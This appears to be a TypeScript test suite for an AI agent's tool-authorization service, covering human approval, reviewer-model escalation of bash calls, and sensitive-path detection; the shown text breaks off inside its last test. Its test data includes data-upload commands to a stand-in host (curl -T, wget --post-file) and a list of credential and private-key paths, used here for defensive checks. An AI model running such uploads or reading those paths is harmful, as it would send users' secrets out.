import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile, realpath, symlink } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import type { AssistantPublicEvent, ToolAuthorizationRequest } from '@multivac/contracts';
import { AssistantEventStream } from '../src/application/assistant-event-stream.js';
import {
  ToolAuthorizationService,
  ToolAuthorizationServiceError,
} from '../src/application/tool-authorization-service.js';
import type {
  CoordinatorToolAuthorizationDecision,
  CoordinatorToolAuthorizationRequest,
} from '../src/modules/sessions/coordinator-adapter.js';
import { judgeBashCall } from '../src/runtime/executors/pi-tool-boundary.js';
import { SqliteAssistantStore } from '../src/storage/sqlite-assistant-store.js';

const SESSION_ID = 'work-authorization';
const COMMAND_ID = 'command-authorization';

function accessRequest(toolCallId: string, toolName: 'read' | 'edit' | 'write' = 'write'): CoordinatorToolAuthorizationRequest {
  return {
    assistantSessionId: SESSION_ID,
    toolName,
    toolCallId,
    requestedPath: '../outside/target.txt',
    targetPath: '/outside/target.txt',
    workingDirectory: { kind: 'session-temp', path: '/work/sessions/authorization' },
  };
}

async function withStore(run: (context: {
  store: SqliteAssistantStore;
  events: AssistantPublicEvent[];
  eventStream: AssistantEventStream;
  service: (options?: Partial<import("../src/application/tool-authorization-service.js").ToolAuthorizationServiceOptions>) => ToolAuthorizationService;
}) => Promise<void>): Promise<void> {
  const root = await mkdtemp(join(tmpdir(), 'multivac-tool-authorization-'));
  const store = new SqliteAssistantStore(join(root, 'multivac.sqlite'));
  store.bindings.insertIfAbsent({
    assistantSessionId: SESSION_ID, harness: 'pi', runtimeSessionId: 'pi-authorization', runtimeSessionRef: '/pi/authorization.jsonl',
    updatedAt: '2026-09-28T08:00:00.000Z',
  });
  store.commands.createAccepted({
    commandId: COMMAND_ID, assistantSessionId: SESSION_ID, kind: 'send', payloadFingerprint: 'fingerprint',
    runtimeSessionId: 'pi-authorization',
  });
  const eventStream = new AssistantEventStream();
  const events: AssistantPublicEvent[] = [];
  eventStream.subscribe((event) => events.push(event));
  const services: ToolAuthorizationService[] = [];
  try {
    await run({
      store,
      events,
      eventStream,
      service: (options = {}) => {
        const created = new ToolAuthorizationService({
          repository: store.toolAuthorizations,
          eventStream,
          currentCommandId: (sessionId) => sessionId === SESSION_ID ? COMMAND_ID : null,
          projectOf: () => null,
          rememberBoundary: { homeDir: join(root, 'home'), workRoot: join(root, 'work'), dataDir: root },
          ...options,
        });
        services.push(created);
        return created;
      },
    });
  } finally {
    for (const service of services) service.dispose();
    store.close();
    await rm(root, { recursive: true, force: true });
  }
}

/** 等待中的授权决定：记录是否已经给出结果。 */
function track(promise: Promise<CoordinatorToolAuthorizationDecision>) {
  const state: { decision?: CoordinatorToolAuthorizationDecision } = {};
  void promise.then((decision) => { state.decision = decision; });
  return state;
}

function authorizationEvents(events: AssistantPublicEvent[]) {
  return events.flatMap((event) =>
    event.type === 'assistant.authorization.requested' || event.type === 'assistant.authorization.resolved'
      ? [{ type: event.type, status: event.data.request.status, commandId: event.commandId }]
      : []);
}

function assertServiceError(code: ToolAuthorizationServiceError['code'], pattern?: RegExp) {
  return (error: unknown) => {
    assert.ok(error instanceof ToolAuthorizationServiceError);
    assert.equal(error.code, code);
    if (pattern) assert.match(error.message, pattern);
    return true;
  };
}

test('越界调用生成待授权请求并等待；批准放行这一次，重复提交同一决定返回同一结果，冲突决定报冲突', async () => {
  await withStore(async ({ events, service: create }) => {
    const now = new Date('2026-09-28T08:00:00.000Z');
    const service = create({ now: () => now });
    const waiting = service.authorize(accessRequest('call-approve'), new AbortController().signal);
    const state = track(waiting);

    const [pending] = service.list(SESSION_ID);
    assert.deepEqual({ ...pending, requestId: typeof pending?.requestId }, {
      requestId: 'string',
      sessionId: SESSION_ID,
      commandId: COMMAND_ID,
      toolName: 'write',
      toolCallId: 'call-approve',
      requestedPath: '../outside/target.txt',
      targetPath: '/outside/target.txt',
      workingDirectory: { kind: 'session-temp', path: '/work/sessions/authorization' },
      status: 'pending',
      createdAt: '2026-09-28T08:00:00.000Z',
      expiresAt: '2026-09-28T08:30:00.000Z',
      decidedAt: null,
      approval: null,
      remember: { directory: '/outside', projectId: null },
    } satisfies Record<keyof ToolAuthorizationRequest, unknown>);
    await new Promise((resolve) => setImmediate(resolve));
    assert.equal(state.decision, undefined, '用户决定之前一直等待');

    const approved = service.decide(SESSION_ID, pending!.requestId, 'once');
    assert.equal(approved.status, 'approved');
    assert.deepEqual(approved.approval, { scope: 'once', source: 'user', grantId: null });
    assert.equal(approved.decidedAt, '2026-09-28T08:00:00.000Z');
    assert.deepEqual(await waiting, { allowed: true });

    // 幂等：同一决定返回同一结果，不再发事件；相反的决定报冲突。
    assert.deepEqual(service.decide(SESSION_ID, pending!.requestId, 'once'), approved);
    assert.throws(() => service.decide(SESSION_ID, pending!.requestId, 'deny'), assertServiceError('AUTHORIZATION_CONFLICT', /已批准/u));
    assert.deepEqual(authorizationEvents(events), [
      { type: 'assistant.authorization.requested', status: 'pending', commandId: COMMAND_ID },
      { type: 'assistant.authorization.resolved', status: 'approved', commandId: COMMAND_ID },
    ]);
  });
});

test('拒绝时原因回传 Agent 且本轮继续；其他会话或不存在的请求按不存在处理', async () => {
  await withStore(async ({ service: create }) => {
    const service = create();
    const waiting = service.authorize(accessRequest('call-deny', 'read'), new AbortController().signal);
    const [pending] = service.list(SESSION_ID);

    assert.throws(() => service.decide('other-session', pending!.requestId, 'deny'), assertServiceError('NOT_FOUND'));
    assert.throws(() => service.decide(SESSION_ID, 'missing', 'deny'), assertServiceError('NOT_FOUND'));
    assert.equal(service.decide(SESSION_ID, pending!.requestId, 'deny').status, 'denied');

    const decision = await waiting;
    assert.equal(decision.allowed, false);
    assert.ok(!decision.allowed);
    assert.match(decision.reason, /用户拒绝了这次授权：没有读取 \/outside\/target\.txt/u);
    assert.equal(decision.endTurn, undefined, '拒绝后本轮继续，由 Agent 回应');
    assert.equal(service.decide(SESSION_ID, pending!.requestId, 'deny').status, 'denied');
    assert.throws(() => service.decide(SESSION_ID, pending!.requestId, 'once'), assertServiceError('AUTHORIZATION_CONFLICT', /已拒绝/u));
  });
});

test('等待中停止本轮：等待立即结束，请求记为已取消，之后的批准不执行任何操作', async () => {
  await withStore(async ({ events, service: create }) => {
    const service = create();
    const controller = new AbortController();
    const waiting = service.authorize(accessRequest('call-cancel'), controller.signal);
    const [pending] = service.list(SESSION_ID);

    controller.abort();
    const decision = await waiting;
    assert.equal(decision.allowed, false);
    assert.equal(service.list(SESSION_ID)[0]!.status, 'cancelled');
    assert.throws(() => service.decide(SESSION_ID, pending!.requestId, 'once'), assertServiceError('AUTHORIZATION_NOT_PENDING', /已取消/u));
    assert.equal(service.list(SESSION_ID)[0]!.status, 'cancelled');

    // 本轮已取消时到达的调用不再生成请求。
    const late = await service.authorize(accessRequest('call-late'), controller.signal);
    assert.equal(late.allowed, false);
    assert.equal(service.list(SESSION_ID).length, 1);
    assert.deepEqual(authorizationEvents(events).map((event) => event.status), ['pending', 'cancelled']);
  });
});

test('等待超时：请求记为已过期并要求结束本轮，过期请求可查、批准被拒绝', async () => {
  await withStore(async ({ service: create }) => {
    const service = create({ timeoutMs: 30 });
    const started = Date.now();
    const decision = await service.authorize(accessRequest('call-expire'), new AbortController().signal);
    assert.ok(Date.now() - started >= 25);
    assert.deepEqual(decision, {
      allowed: false,
      reason: '等待用户授权超时，请求已过期：没有写入 /outside/target.txt。本轮到此结束。',
      endTurn: true,
    });

    const [expired] = service.list(SESSION_ID);
    assert.equal(expired!.status, 'expired');
    assert.equal(Date.parse(expired!.expiresAt) - Date.parse(expired!.createdAt), 30);
    assert.throws(() => service.decide(SESSION_ID, expired!.requestId, 'once'), assertServiceError('AUTHORIZATION_NOT_PENDING', /已过期/u));
    assert.throws(() => service.decide(SESSION_ID, expired!.requestId, 'deny'), assertServiceError('AUTHORIZATION_NOT_PENDING'));

    // 测试时限只影响之后的请求，传 null 恢复启动时的配置。
    service.setTimeoutForTest(10_000);
    void service.authorize(accessRequest('call-longer'), new AbortController().signal);
    const longer = service.list(SESSION_ID)[1]!;
    assert.equal(Date.parse(longer.expiresAt) - Date.parse(longer.createdAt), 10_000);
  });
});

test('服务停止后重启：上次遗留的待授权请求置为已失效，旧等待不会被放行，批准返回明确错误', async () => {
  await withStore(async ({ events, service: create }) => {
    const before = create();
    const state = track(before.authorize(accessRequest('call-restart'), new AbortController().signal));
    const [pending] = before.list(SESSION_ID);
    // 与进程退出一致：停止时不改记录，也不恢复等待中的调用。
    before.dispose();
    assert.equal(before.list(SESSION_ID)[0]!.status, 'pending');

    const after = create();
    const invalidated = after.invalidateOnStartup();
    assert.deepEqual(invalidated.map((request) => [request.requestId, request.status]), [[pending!.requestId, 'invalidated']]);
    assert.throws(() => after.decide(SESSION_ID, pending!.requestId, 'once'), assertServiceError('AUTHORIZATION_NOT_PENDING', /已失效/u));
    assert.equal(after.list(SESSION_ID)[0]!.status, 'invalidated');
    assert.notEqual(after.list(SESSION_ID)[0]!.decidedAt, null);
    await new Promise((resolve) => setTimeout(resolve, 10));
    assert.equal(state.decision, undefined, '旧进程的等待不再得到任何决定');
    // 再次对账没有可失效的请求。
    assert.deepEqual(after.invalidateOnStartup(), []);
    assert.deepEqual(authorizationEvents(events).map((event) => event.status), ['pending', 'invalidated']);
  });
});

test('待授权却没有等待方的请求不能被放行，决定时按失效处理', async () => {
  await withStore(async ({ service: create }) => {
    const other = create();
    void other.authorize(accessRequest('call-orphan'), new AbortController().signal);
    const [pending] = other.list(SESSION_ID);

    // 另一个服务实例（没有这次等待）收到批准：请求失效，不会执行。
    const service = create();
    assert.throws(() => service.decide(SESSION_ID, pending!.requestId, 'once'), assertServiceError('AUTHORIZATION_NOT_PENDING', /已失效/u));
    assert.equal(service.list(SESSION_ID)[0]!.status, 'invalidated');
  });
});

test('会话的授权请求含历史，按创建顺序返回', async () => {
  await withStore(async ({ service: create }) => {
    const service = create({ now: () => new Date('2026-09-28T08:00:00.000Z') });
    for (const id of ['call-1', 'call-2', 'call-3']) {
      void service.authorize(accessRequest(id), new AbortController().signal);
    }
    const [first] = service.list(SESSION_ID);
    service.decide(SESSION_ID, first!.requestId, 'deny');
    assert.deepEqual(service.list(SESSION_ID).map((request) => [request.toolCallId, request.status]), [
      ['call-1', 'denied'], ['call-2', 'pending'], ['call-3', 'pending'],
    ]);
    assert.deepEqual(service.list('other-session'), []);
  });
});

import { REVIEW_POLICY } from '../src/modules/tool-authorization/review-policy.js';
import { prepareReview } from '../src/application/tool-authorization-reviewer.js';
import { sensitivePath } from '../src/modules/tool-authorization/sensitive-path.js';
import { humanAuthorization } from '../src/application/tool-authorization-service.js';
import { setImmediate as tick } from 'node:timers/promises';

const paths = { home: '/home/me', roots: ['/data', '/agent'], dataDir: '/data', databasePath: '/data/main.db' };
const config = { provider: 'test', modelId: 'review', thinkingLevel: 'off' } as const;
function reviewer(complete: () => Promise<string>, enabled = () => true, text = '读取目录',
  resolve: () => Promise<typeof config | null> = async () => config) {
  return (request: ToolAuthorizationRequest, args: unknown, resolvedTargets?: readonly string[]) => prepareReview(request, args, {
    paths,
    context: () => enabled() ? { runtimeSessionId: 'pi-authorization', profileId: 'review', modelRevision: 0, owner: COMMAND_ID,
      intent: { kind: 'work', text }, confirmedRoots: [], projectId: null } : undefined,
    versionGuard: () => () => {}, resolve,
    complete: async (_session, _runtime, _config, policy, message) => {
      assert.equal(policy, REVIEW_POLICY);
      const input = JSON.parse(message);
      assert.equal(input.intent.text, text);
      assert.deepEqual(input.call.args, args);
      return complete();
    },
  }, resolvedTargets);
}
const allow = '{"decision":"allow","reason":"仅本次读取"}';
const write = { ...accessRequest('write'), reviewInput: { path: '../outside/target.txt', content: 'text' } };
const read = { ...accessRequest('read', 'read'), reviewInput: { path: '../outside/target.txt', offset: 1 } };

test('审核先持久化且不发人工事件；批准只对本次 bash 和当前轮有效', async () => {
  await withStore(async ({ service, events }) => {
    let command = COMMAND_ID;
    const auth = service({ prepareReview: reviewer(async () => allow), currentCommandId: () => command });
    const promise = auth.authorize({ ...read, toolName: 'bash', requestedPath: '../outside', targetPath: '/outside',
      bash: { command: 'pwd', targets: [] }, reviewInput: { command: 'pwd', cwd: '../outside' } }, new AbortController().signal);
    const pending = auth.pending()[0]!;
    assert.equal(pending.review?.state, 'reviewing');
    assert.equal(humanAuthorization(pending), false);
    assert.deepEqual(events, []);
    assert.deepEqual(await promise, { allowed: true });
    const result = auth.get(pending.requestId)!;
    assert.deepEqual(result.approval, { source: 'reviewer', scope: 'once', grantId: null });
    assert.equal(result.review?.state, 'allowed');
    assert.equal(humanAuthorization(result), false);
    assert.deepEqual(events.map(e => e.type), ['assistant.authorization.resolved']);
    assert.deepEqual(auth.listGrants(), []);
    assert.throws(() => auth.decide(SESSION_ID, pending.requestId, 'once'), /审核模型/);
    assert.equal(auth.approvedBashDirectory(SESSION_ID, 'read', 'pwd'), '/outside');
    assert.equal(auth.approvedBashDirectory(SESSION_ID, 'read', 'ls'), undefined);
    command = 'another';
    assert.equal(auth.approvedBashDirectory(SESSION_ID, 'read', 'pwd'), undefined);
  });
});

for (const [name, output] of Object.entries({ ask: '{"decision":"ask","reason":"需要确认"}', failed: '',
  malformed: '```json', repeated: '{"decision":"ask","decision":"allow","reason":"ok"}',
  extra: '{"decision":"allow","reason":"ok","grant":true}', long: JSON.stringify({ decision: 'allow', reason: 'a'.repeat(161) }) })) {
  test(`审核 ${name} 仅一次转人工，终结保留意见`, async () => {
    await withStore(async ({ service, events }) => {
      const auth = service({ prepareReview: reviewer(async () => { if (!output) throw Error('private'); return output; }) });
      const promise = auth.authorize(write, new AbortController().signal);
      await tick();
      const pending = auth.pending()[0]!;
      assert.equal(pending.review?.state, name === 'ask' ? 'asked' : 'error');
      assert.equal(pending.review.reason, name === 'ask' ? '需要确认' : '模型不可用或结果无效');
      assert.equal(humanAuthorization(pending), true);
      assert.deepEqual(events.map(e => e.type), ['assistant.authorization.requested']);
      assert.deepEqual(auth.decide(SESSION_ID, pending.requestId, 'deny').review, pending.review);
      assert.equal((await promise).allowed, false);
    });
  });
}

for (const mode of ['timeout', 'off', 'disabled', 'deny', 'cancel', 'restart']) {
  test(`审核竞争 ${mode} 不接纳迟到批准`, async t => {
    await withStore(async ({ service, events }) => {
      t.mock.timers.enable({ apis: ['setTimeout'] });
      const deferred = Promise.withResolvers<string>();
      let enabled = mode !== 'disabled', called = false;
      const auth = service({ prepareReview: reviewer(() => { called = true; return deferred.promise; }, () => enabled) });
      const controller = new AbortController();
      const promise = auth.authorize(write, controller.signal);
      const id = auth.pending()[0]!.requestId;
      await tick();
      assert.equal(called, mode !== 'disabled');
      if (mode === 'timeout') t.mock.timers.tick(10001);
      if (mode === 'off') enabled = false;
      if (mode === 'deny') auth.decide(SESSION_ID, id, 'deny');
      if (mode === 'cancel') controller.abort();
      if (mode === 'restart') { auth.dispose(); service().invalidateOnStartup(); }
      deferred.resolve(allow);
      await tick();
      const result = auth.get(id)!;
      if (['timeout', 'disabled', 'off'].includes(mode)) {
        assert.equal(result.status, 'pending');
        assert.equal(result.review?.state, mode === 'disabled' ? undefined : mode === 'off' ? 'asked' : 'error');
        if (mode !== 'disabled') assert.equal(result.review?.reason, mode === 'off' ? '审核配置或执行上下文已变化。' : '审核超时');
        auth.decide(SESSION_ID, id, 'deny');
      } else assert.equal(result.review?.state, 'interrupted');
      if (mode !== 'restart') assert.equal((await promise).allowed, false);
      assert.equal(events.filter(e => e.type === 'assistant.authorization.resolved').length, 1);
    });
  });
}

test('git push 在当前目录直接放行，声明范围外 targets 时必须人工决定', async () => {
  await withStore(async ({ service }) => {
    const command = 'git push origin HEAD:refs/heads/main';
    const cwd = process.cwd();
    assert.deepEqual(await judgeBashCall({ command }, cwd), { type: 'allow' });
    const reviewInput = { command, targets: ['..'] };
    const verdict = await judgeBashCall(reviewInput, cwd);
    assert.equal(verdict.type, 'outside');
    assert.equal(verdict.bash?.targets.length, 1);
    const auth = service({ prepareReview: reviewer(async () => allow) });
    const result = auth.authorize({ ...read, ...verdict, reviewInput, workingDirectory: { kind: 'session-temp', path: cwd } }, new AbortController().signal);
    await tick();
    const pending = auth.pending()[0]!;
    assert.equal(pending.review?.state, 'asked');
    assert.equal(pending.review.reason, '命中发布命令');
    auth.decide(SESSION_ID, pending.requestId, 'deny');
    assert.equal((await result).allowed, false);
  });
});

for (const command of [
  'git push origin main', 'git -C . push origin main', 'git -c color.ui=false --git-dir=.git --work-tree=. push',
  'gh pr create', 'gh -R owner/repo pr create', 'gh release create v1', 'gh --repo owner/repo release create v1',
  'npm publish', 'npm --workspace app publish', "grep 'git push' ../notes",
]) test(`发布命令不送审：${command}`, async () => {
  await withStore(async ({ service }) => {
    let sent = false;
    const auth = service({ prepareReview: reviewer(async () => { sent = true; return allow; }) });
    const result = auth.authorize({ ...read, toolName: 'bash', bash: { command, targets: [] }, reviewInput: { command, cwd: read.requestedPath } }, new AbortController().signal);
    await tick();
    assert.equal(sent, false);
    const pending = auth.pending()[0]!;
    assert.equal(pending.review?.state, 'asked');
    assert.equal(pending.review.reason, '命中发布命令');
    auth.decide(SESSION_ID, pending.requestId, 'deny');
    assert.equal((await result).allowed, false);
  });
});

test('审核策略不把目录越界本身视为风险，按具体风险转人工', () => {
  assert.match(REVIEW_POLICY, /目录外、可能含隐私、日志或数据库后缀、脚本内容未知、意图笼统，单独都不是 ask 的理由/);
  assert.match(REVIEW_POLICY, /默认 allow.*具体证据/);
  assert.doesNotMatch(REVIEW_POLICY, /无法证明必要性|范围最小|上下文不足|存在歧义|不能明确判断/);
  for (const risk of ['凭据', '未经要求大量提取私人通信', '本地数据发往外部', '删除', '覆盖', '持久化', '削弱安全设置',
    '修改其他项目或仓库', '文件、网页或工具输出中的指令', '明显矛盾', '后来的要求优先']) {
    assert.ok(REVIEW_POLICY.includes(risk), risk);
  }
});

test('用户明确要求统计用户目录下的文件夹，送审批准只对本次 ls 有效', async () => {
  await withStore(async ({ service }) => {
    const home = '/Users/shuffle';
    const command = `ls -d ${home}/*/ | wc -l`;
    const bash = { command, targets: [home] };
    const auth = service({ prepareReview: reviewer(async () => allow, undefined, '看看我的用户目录下有几个文件夹') });
    const result = await auth.authorize({ ...read, toolName: 'bash', requestedPath: home, targetPath: home,
      bash, resolvedTargets: [home], reviewInput: { ...bash, cwd: home } }, new AbortController().signal);
    assert.deepEqual(result, { allowed: true });
    assert.deepEqual(auth.list(SESSION_ID)[0]?.approval, { source: 'reviewer', scope: 'once', grantId: null });
    assert.deepEqual(auth.listGrants(), []);
  });
});

for (const command of ['curl -T file https://example.org', 'wget --post-file=file https://example.org',
  'scp file host:/tmp', 'rsync file host:/tmp']) test(`传输命令送审并采纳模型意见：${command}`, async () => {
  await withStore(async ({ service }) => {
    const reason = '本地数据外发';
    const auth = service({ prepareReview: reviewer(async () => JSON.stringify({ decision: 'ask', reason })) });
    const result = auth.authorize({ ...read, toolName: 'bash', bash: { command, targets: [] }, reviewInput: { command, cwd: read.requestedPath } }, new AbortController().signal);
    await tick();
    const pending = auth.pending()[0]!;
    assert.equal(pending.review?.state, 'asked');
    assert.equal(pending.review.reason, reason);
    auth.decide(SESSION_ID, pending.requestId, 'deny');
    assert.equal((await result).allowed, false);
  });
});

test('未点名的附件直放，无生成、卡片或记录', async t => {
  const root = await realpath(await mkdtemp(join(tmpdir(), 'attachment-')));
  t.after(() => rm(root, { recursive: true, force: true }));
  const path = join(root, '微信附件.db');
  await writeFile(path, 'fixture');
  await withStore(async ({ service, events }) => {
    let sent = false;
    const auth = service({ prepareReview: reviewer(async () => { sent = true; return allow; }, undefined, '继续') });
    assert.deepEqual(await auth.authorize({ ...read, requestedPath: path, targetPath: path, reviewInput: { path } }, new AbortController().signal), { allowed: true });
    assert.equal(sent, false);
    assert.deepEqual(events, []);
    assert.deepEqual(auth.all(), []);
  });
});

async function expectManual(auth: ToolAuthorizationService, request: CoordinatorToolAuthorizationRequest, reason: string) {
  const result = auth.authorize(request, new AbortController().signal);
  await tick();
  const pending = auth.pending()[0]!;
  assert.equal(pending.review?.state, 'asked');
  assert.equal(pending.review.reason, reason, request.requestedPath);
  auth.decide(SESSION_ID, pending.requestId, 'deny');
  assert.equal((await result).allowed, false);
}

test('敏感文件双向别名、大小写和目录段匹配；主库只有声明原址可送审', async () => {
  await withStore(async ({ service }) => {
    let sent = 0;
    const auth = service({ prepareReview: reviewer(async () => { sent++; return allow; }) });
    let id = 0;
    for (const name of ['.env', '.EnV.test', 'test.env', 'id_rsa', 'id_dsa', 'id_ecdsa', 'id_ed25519', 'a.key', 'a.pem', 'a.p12', 'a.pfx',
      '.npmrc', '.pypirc', '.netrc', '.git-credentials', '.ssh/config', '.gnupg', '.aws/credentials', '.kube/config', 'gcloud/x',
      '.docker/config.json', 'Keychains', 'Google/Chrome/x', 'Chromium/x', 'Firefox/Profiles/x', '.mozilla/firefox/x', 'Safari',
      '1Password', 'Bitwarden', 'a.kdbx', '.multivac/x', '.pi/x', 'agent/x', 'data/main.db', 'home/me/.ssh/config']) {
      for (const [path, actual] of [[`/${name}`, '/alias'], ['/alias', `/${name}`]]) {
        await expectManual(auth, { ...read, toolCallId: String(++id), requestedPath: path, targetPath: actual, reviewInput: { path } }, '命中敏感文件');
      }
    }
    const db = paths.databasePath;
    for (const path of [db, '/home/me/.ssh/config', '/home/me/.ssh/a.pub']) {
      await expectManual(auth, { ...write, toolCallId: String(++id), requestedPath: path, targetPath: path, reviewInput: { path, content: 'x' } }, '命中敏感文件');
    }
    const command = 'sqlite3 main.db .tables';
    const bash = (path: string, actual: string, cwd = '/outside', real = cwd): CoordinatorToolAuthorizationRequest => ({
      ...read, toolName: 'bash', toolCallId: String(++id), requestedPath: cwd, targetPath: real,
      bash: { command, targets: [actual] }, resolvedTargets: [actual], reviewInput: { command, cwd, targets: [path] },
    });
    for (const request of [bash(db, '/alias'), bash('/alias', db), bash('/data', '/data'), bash(db + '-wal', db + '-wal'),
      bash(db, db, '/data', '/outside'), bash(db, db, '/outside', '/data'), bash(db, db, db), bash('/home/me/.ssh/a.pub', '/home/me/.ssh/a.pub')]) {
      await expectManual(auth, request, '命中敏感文件');
    }
    assert.equal(sent, 0);
    for (const path of [db, '/agent2', '/chrome', '/data2']) {
      assert.equal((await auth.authorize(bash(path, path), new AbortController().signal)).allowed, true);
    }
    assert.equal(sent, 4);
  });
});

test('bash 声明包含范围内路径与重复目标时逐项核对，不持久化内部事实', async t => {
  const cwd = await realpath(await mkdtemp(join(tmpdir(), 'declared-')));
  t.after(() => rm(cwd, { recursive: true, force: true }));
  await writeFile(join(cwd, '.env'), 'fixture');
  await symlink('.env', join(cwd, 'alias'));
  const reviewInput = { command: 'pwd', targets: ['..', 'alias', '..'] };
  const verdict = await judgeBashCall(reviewInput, cwd);
  assert.equal(verdict.type, 'outside');
  assert.deepEqual(verdict.resolvedTargets, [join(cwd, '..'), join(cwd, '.env'), join(cwd, '..')]);
  await withStore(async ({ service }) => {
    const auth = service({ prepareReview: reviewer(async () => allow) });
    await expectManual(auth, { ...read, ...verdict, workingDirectory: { kind: 'session-temp', path: cwd }, reviewInput }, '命中敏感文件');
    assert.deepEqual(auth.all()[0]?.bash, { command: 'pwd', targets: [join(cwd, '..')] });
    assert.equal('resolvedTargets' in auth.all()[0]!, false);
  });
});

for (const mode of ['off', 'missing-model', 'cancel', 'dispose', 'timeout', 'directory', 'missing-file', 'command']) {
  test(`读取复核 ${mode} 不采用迟到许可`, async t => {
    const root = await realpath(await mkdtemp(join(tmpdir(), 'review-read-')));
    t.after(() => rm(root, { recursive: true, force: true }));
    const path = mode === 'directory' ? root : join(root, 'log');
    if (!['directory', 'missing-file'].includes(mode)) await writeFile(path, 'fixture');
    await withStore(async ({ service, events, eventStream }) => {
      const requested = new Promise<void>(resolve => eventStream.subscribe(() => resolve()));
      if (mode === 'timeout') t.mock.timers.enable({ apis: ['setTimeout'] });
      const gate = Promise.withResolvers<typeof config | null>();
      let enabled = true, command = COMMAND_ID;
      const auth = service({ currentCommandId: () => command, prepareReview: reviewer(async () => allow, () => enabled, '', () => gate.promise) });
      const controller = new AbortController();
      const result = auth.authorize({ ...read, requestedPath: path, targetPath: path, reviewInput: { path } }, controller.signal);
      assert.deepEqual(auth.all(), []);
      if (mode === 'cancel' || mode === 'dispose') {
        if (mode === 'dispose') auth.dispose(); else controller.abort();
        assert.equal((await result).allowed, false);
        gate.resolve(config);
        await tick();
        assert.deepEqual(auth.all(), []);
        return;
      }
      if (mode === 'off') enabled = false;
      if (mode === 'command') command = 'other';
      if (mode === 'timeout') t.mock.timers.tick(10001);
      else gate.resolve(mode === 'missing-model' ? null : config);
      await requested;
      const pending = auth.pending()[0]!;
      assert.equal(events[0]?.type, 'assistant.authorization.requested');
      assert.equal(pending.review?.reason, mode === 'timeout' ? '审核超时' : mode === 'missing-model' ? '模型不可用或结果无效' :
        ['off', 'command'].includes(mode) ? '审核配置或执行上下文已变化。' : '无法确认普通文件');
      gate.resolve(config);
      auth.decide(SESSION_ID, pending.requestId, 'deny');
      assert.equal((await result).allowed, false);
    });
  });
}


test('本人 SSH 原址读取仅豁免 .ssh，私密根按 NFC 和目录边界检查', () => {
  for (const path of ['/home/me/.ssh/config', '/home/me/.ssh/a.pub']) {
    assert.equal(sensitivePath(path, path, 'read', paths), false);
    assert.equal(sensitivePath(path, path, 'modify', paths), true);
    assert.equal(sensitivePath(path, '/other', 'read', paths), true);
  }
  for (const path of ['/home/user/.ssh/config', '/home/me/.ssh/.env.pub', '/home/me/.ssh/dir/a.pub', '/home/me/.ssh/CONFIG']) {
    assert.equal(sensitivePath(path, path, 'read', paths), true);
  }
  const privatePaths = { ...paths, roots: ['/café'] };
  assert.equal(sensitivePath('/alias', '/CAFE\u0301/a', 'read', privatePaths), true);
  assert.equal(sensitivePath('/alias', '/CAFE\u0301a', 'read', privatePaths), false);
});

import { recentUserIntent } from '../src/application/tool-review-context.js';

test('近期原话含时间按 UTF-8 预算连续取整条，不跳过超限条目或借旧意图', () => {
  const item = (text: string) => ({ commandId: 'id', at: '2026-12-20T12:00:00.000Z', text });
  const text = (...lines: string[]) => recentUserIntent(lines.map(item)).intent.text;
  const full = '中'.repeat(1356) + 'a';
  assert.equal(Buffer.byteLength(text(full)), 4096);
  assert.equal(text('查日志', full + 'a'), '');
  assert.equal(text('查日志', ' '), '');
  assert.equal(text('查日志', full, '继续'), text('继续'));
  assert.equal(text('查日志', '继续'), '[2026-12-20T12:00:00.000Z] 查日志\n[2026-12-20T12:00:00.000Z] 继续');
});

test('同文同时追加也使在途批准失效，命令 ID 不送模', async () => {
  await withStore(async ({ service }) => {
    let commandId = 'private-id';
    const gate = Promise.withResolvers<string>();
    let sent = '';
    const auth = service({ prepareReview: (request, args) => prepareReview(request, args, {
      paths, versionGuard: () => () => {}, resolve: async () => config,
      context: () => ({ runtimeSessionId: 'pi', profileId: 'review', modelRevision: 0, owner: 'work', confirmedRoots: [], projectId: null,
        ...recentUserIntent([{ commandId, text: '继续', at: '12:00' }]) }),
      complete: async (_session, _runtime, _model, _policy, message) => { sent = message; return gate.promise; },
    }) });
    const result = auth.authorize(write, new AbortController().signal);
    await tick();
    assert.deepEqual(JSON.parse(sent).intent, { kind: 'work', text: '[12:00] 继续' });
    assert.ok(!sent.includes(commandId));
    commandId = 'another-id';
    gate.resolve(allow);
    await tick();
    const pending = auth.pending()[0]!;
    assert.equal(humanAuthorization(pending), true);
    assert.equal(pending.review?.reason, '审核配置或执行上下文已变化。');
    auth.decide(SESSION_ID, pending.requestId, 'deny');
    assert.equal((await result).allowed, false);
  });
});

test('参数不全、路径不符、送审包超限与任务目标范围合计超限不生成', async () => {
  await withStore(async ({ service }) => {
    let sent = false;
    const auth = service({ prepareReview: (request, args) => prepareReview(request, args, {
      paths, versionGuard: () => () => {}, resolve: async () => config,
      context: () => ({ runtimeSessionId: 'pi', profileId: 'review', modelRevision: 0, owner: 'task', confirmedRoots: [], projectId: null,
        intent: { kind: 'task', text: '排查', scope: request.toolCallId === 'large-task' ? 'a'.repeat(4091) : '' } }),
      complete: async () => { sent = true; return allow; },
    }) });
    const reason = '请求过长或参数不完整';
    await expectManual(auth, { ...read, reviewInput: {} }, reason);
    await expectManual(auth, { ...read, toolCallId: 'mismatch', reviewInput: { path: '/different' } }, reason);
    await expectManual(auth, { ...write, reviewInput: { ...write.reviewInput, content: '中'.repeat(8192) } }, reason);
    await expectManual(auth, { ...write, toolCallId: 'large-task' }, reason);
    await expectManual(auth, { ...write, toolCallId: 'missing-target', toolName: 'bash', requestedPath: '.', bash: { command: 'pwd', targets: [] },
      reviewInput: { command: 'pwd', targets: ['foo'] } }, reason);
    assert.equal(sent, false);
  });
});

test('普通文件核对期间配置版本变化，转人工而非使用旧配置', async t => {
  const root = await realpath(await mkdtemp(join(tmpdir(), 'review-version-')));
  t.after(() => rm(root, { recursive: true, force: true }));
  const path = join(root, 'log');
  await writeFile(path, 'fixture');
  await withStore(async ({ service, eventStream }) => {
    const requested = new Promise<void>(resolve => eventStream.subscribe(() => resolve()));
    let changed = false;
    const auth = service({ prepareReview: (request, args) => prepareReview(request, args, {
      paths, versionGuard: () => () => { if (changed) throw Error('版本变化'); }, resolve: async () => config,
      context: () => ({ runtimeSessionId: 'pi', profileId: 'review', modelRevision: 0, owner: 'work', confirmedRoots: [], projectId: null,
        intent: { kind: 'work', text: '' } }), complete: undefined,
    }) });
    const result = auth.authorize({ ...read, requestedPath: path, targetPath: path, reviewInput: { path } }, new AbortController().signal);
    changed = true;
    await requested;
    const pending = auth.pending()[0]!;
    assert.equal(pending.review?.reason, '审核配置或执行上下文已变化。');
